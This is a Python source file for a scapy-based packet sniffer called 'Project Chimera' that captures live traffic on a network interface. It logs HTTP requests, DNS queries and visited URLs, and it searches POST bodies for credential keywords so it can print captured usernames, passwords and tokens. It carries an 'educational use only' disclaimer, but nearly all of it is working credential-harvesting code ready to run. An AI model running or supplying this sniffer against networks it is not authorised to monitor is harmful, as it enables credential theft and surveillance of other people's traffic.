"""
Project Chimera - Packet Sniffer
=================================
Network traffic capture and analysis.
Extracts credentials from unencrypted HTTP traffic.

EDUCATIONAL USE ONLY - Only use on networks you own!
"""

import scapy.all as scapy
from scapy.layers import http
import re
import argparse
from datetime import datetime
from collections import defaultdict

# ==================== PACKET SNIFFER ====================
class PacketSniffer:
    """
    Network packet sniffer with protocol analysis.
    Captures and decodes HTTP traffic, extracts potential credentials.
    """
    
    def __init__(self, interface=None):
        self.interface = interface
        self.packet_count = 0
        self.credentials = []
        self.http_requests = []
        self.dns_queries = []
        
        # Keywords that might indicate credentials
        self.credential_keywords = [
            'user', 'username', 'login', 'email', 'mail',
            'pass', 'password', 'pwd', 'secret', 'token',
            'auth', 'session', 'credential', 'key'
        ]
    
    def process_packet(self, packet):
        """Process each captured packet"""
        self.packet_count += 1
        
        # Check for HTTP layer
        if packet.haslayer(http.HTTPRequest):
            self.process_http_request(packet)
        
        # Check for DNS
        if packet.haslayer(scapy.DNS) and packet.getlayer(scapy.DNS).qr == 0:
            self.process_dns_query(packet)
    
    def process_http_request(self, packet):
        """Extract info from HTTP requests"""
        http_layer = packet.getlayer(http.HTTPRequest)
        
        request_info = {
            'timestamp': datetime.now().isoformat(),
            'method': http_layer.Method.decode() if http_layer.Method else 'GET',
            'host': http_layer.Host.decode() if http_layer.Host else 'unknown',
            'path': http_layer.Path.decode() if http_layer.Path else '/',
            'src_ip': packet[scapy.IP].src if packet.haslayer(scapy.IP) else 'unknown'
        }
        
        self.http_requests.append(request_info)
        
        # Check for POST data (potential credentials)
        if packet.haslayer(scapy.Raw):
            raw_data = packet[scapy.Raw].load.decode(errors='ignore')
            self.analyze_post_data(raw_data, request_info)
        
        # Log the request
        print(f"[HTTP] {request_info['method']} {request_info['host']}{request_info['path']}")
    
    def analyze_post_data(self, raw_data, request_info):
        """Look for credentials in POST data"""
        raw_lower = raw_data.lower()
        
        # Check if any credential keywords are present
        found_keywords = [kw for kw in self.credential_keywords if kw in raw_lower]
        
        if found_keywords:
            cred_entry = {
                'timestamp': request_info['timestamp'],
                'host': request_info['host'],
                'path': request_info['path'],
                'data': raw_data[:500],  # Truncate for display
                'keywords_found': found_keywords
            }
            self.credentials.append(cred_entry)
            
            print(f"\n[!] POTENTIAL CREDENTIALS FOUND!")
            print(f"    Host: {request_info['host']}")
            print(f"    Data: {raw_data[:200]}...")
            print()
    
    def process_dns_query(self, packet):
        """Log DNS queries"""
        dns_layer = packet.getlayer(scapy.DNS)
        if dns_layer.qd:
            query_name = dns_layer.qd.qname.decode()
            src_ip = packet[scapy.IP].src if packet.haslayer(scapy.IP) else 'unknown'
            
            self.dns_queries.append({
                'query': query_name,
                'src': src_ip,
                'timestamp': datetime.now().isoformat()
            })
            
            print(f"[DNS] {src_ip} -> {query_name}")
    
    def start(self, filter_str=None, count=0):
        """Start packet capture"""
        print("=" * 60)
        print("  PROJECT CHIMERA - Packet Sniffer")
        print("=" * 60)
        print(f"\n[*] Interface: {self.interface or 'default'}")
        print(f"[*] Filter: {filter_str or 'none'}")
        print("[*] Press Ctrl+C to stop\n")
        print("-" * 60)
        
        try:
            scapy.sniff(
                iface=self.interface,
                filter=filter_str,
                prn=self.process_packet,
                store=False,
                count=count if count > 0 else None
            )
        except KeyboardInterrupt:
            pass
        finally:
            self.print_summary()
    
    def print_summary(self):
        """Print capture summary"""
        print("\n" + "=" * 60)
        print("  CAPTURE SUMMARY")
        print("=" * 60)
        print(f"\n[*] Total packets: {self.packet_count}")
        print(f"[*] HTTP requests: {len(self.http_requests)}")
        print(f"[*] DNS queries: {len(self.dns_queries)}")
        print(f"[*] Potential credentials: {len(self.credentials)}")
        
        if self.credentials:
            print("\n[!] CAPTURED CREDENTIALS:")
            for cred in self.credentials:
                print(f"\n    Host: {cred['host']}")
                print(f"    Path: {cred['path']}")
                print(f"    Keywords: {cred['keywords_found']}")
                print(f"    Data: {cred['data'][:100]}...")


# ==================== URL SNIFFER ====================
class URLSniffer:
    """Simplified sniffer that only captures visited URLs"""
    
    def __init__(self):
        self.urls = []
    
    def process(self, packet):
        if packet.haslayer(http.HTTPRequest):
            http_layer = packet.getlayer(http.HTTPRequest)
            host = http_layer.Host.decode() if http_layer.Host else ''
            path = http_layer.Path.decode() if http_layer.Path else '/'
            
            if host:
                url = f"http://{host}{path}"
                if url not in self.urls:
                    self.urls.append(url)
                    print(f"[URL] {url}")
    
    def start(self, interface=None):
        print("[*] URL Sniffer started. Capturing HTTP URLs...")
        try:
            scapy.sniff(iface=interface, filter="tcp port 80", prn=self.process, store=False)
        except KeyboardInterrupt:
            print(f"\n[*] Captured {len(self.urls)} unique URLs")


# ==================== DEMO ====================
def demo_mode():
    """Demonstrate without actual capture"""
    print("=" * 60)
    print("  PROJECT CHIMERA - Packet Sniffer (DEMO MODE)")
    print("=" * 60)
    print("\n[*] This demonstrates network packet analysis.")
    print("[*] No actual capture is performed.\n")
    
    print("Capabilities:")
    print("  - HTTP request/response capture")
    print("  - POST data extraction (credentials)")
    print("  - DNS query logging")
    print("  - Cookie capture")
    print()
    print("Sample Output:")
    print("  [HTTP] POST login.example.com/auth")
    print("  [!] POTENTIAL CREDENTIALS FOUND!")
    print("      Data: username=admin&password=secret123")
    print()
    print("  [DNS] 192.168.1.100 -> api.banking.com.")
    print()
    print("[*] Usage: python sniffer.py -i eth0 -f 'tcp port 80'")


# ==================== MAIN ====================
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Packet Sniffer")
    parser.add_argument("-i", "--interface", help="Network interface")
    parser.add_argument("-f", "--filter", help="BPF filter (e.g., 'tcp port 80')")
    parser.add_argument("-c", "--count", type=int, default=0, help="Number of packets")
    parser.add_argument("--demo", action="store_true", help="Demo mode")
    args = parser.parse_args()
    
    if args.demo:
        demo_mode()
    else:
        sniffer = PacketSniffer(interface=args.interface)
        sniffer.start(filter_str=args.filter, count=args.count)
